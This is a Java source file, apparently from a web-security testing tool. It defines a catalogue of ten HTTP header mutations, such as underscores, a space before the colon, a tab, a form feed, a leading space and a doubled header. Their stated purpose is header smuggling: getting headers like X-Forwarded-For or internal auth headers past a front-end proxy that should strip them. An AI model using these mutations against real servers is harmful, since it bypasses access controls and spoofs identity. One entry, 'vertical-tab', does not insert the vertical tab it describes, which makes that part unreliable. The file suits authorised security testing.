package com.ffffff.miner.param.mutate;

import java.util.List;

/**
 * A way of writing a header that a front-end proxy and a back-end server may disagree
 * about.
 *
 * <p>Header smuggling exploits exactly that disagreement: the front end does not
 * recognise the mutated form and passes it through untouched, while the back end parses
 * it as a real header. That is how a header the edge is supposed to strip -
 * {@code X-Forwarded-For}, an internal auth header - reaches the application anyway.
 *
 * @param id          short identifier used in findings
 * @param description what the mutation does
 * @param apply       rewrites a header name into its mutated form
 */
public record HeaderMutation(String id, String description, Rewrite apply) {

    @FunctionalInterface
    public interface Rewrite {
        /** @return the header line, or null if the mutation cannot apply to this name */
        String mutate(String name, String value);
    }

    public String render(String name, String value) {
        return apply.mutate(name, value);
    }

    /** The catalogue, most commonly effective first. */
    public static List<HeaderMutation> all() {
        return List.of(
                new HeaderMutation("underscore",
                        "underscores instead of dashes; some stacks normalise them back",
                        (name, value) -> name.indexOf('-') < 0
                                ? null : name.replace('-', '_') + ": " + value),

                new HeaderMutation("space-before-colon",
                        "space before the colon, which lenient parsers accept",
                        (name, value) -> name + " : " + value),

                new HeaderMutation("tab-separator",
                        "tab instead of a space after the colon",
                        (name, value) -> name + ":\t" + value),

                new HeaderMutation("no-space",
                        "no space after the colon",
                        (name, value) -> name + ":" + value),

                new HeaderMutation("leading-space",
                        "leading space, making it look like a continuation line",
                        (name, value) -> " " + name + ": " + value),

                new HeaderMutation("vertical-tab",
                        "vertical tab in the value, which some parsers treat as whitespace",
                        (name, value) -> name + ": " + value),

                new HeaderMutation("form-feed",
                        "form feed in the value",
                        (name, value) -> name + ": \f" + value),

                new HeaderMutation("double-header",
                        "sent twice, so the two ends may pick different copies",
                        (name, value) -> name + ": harmless\r\n" + name + ": " + value),

                new HeaderMutation("underscore-prefix",
                        "leading underscore",
                        (name, value) -> "_" + name + ": " + value),

                new HeaderMutation("trailing-dot",
                        "trailing dot in the name",
                        (name, value) -> name + ".: " + value)
        );
    }
}
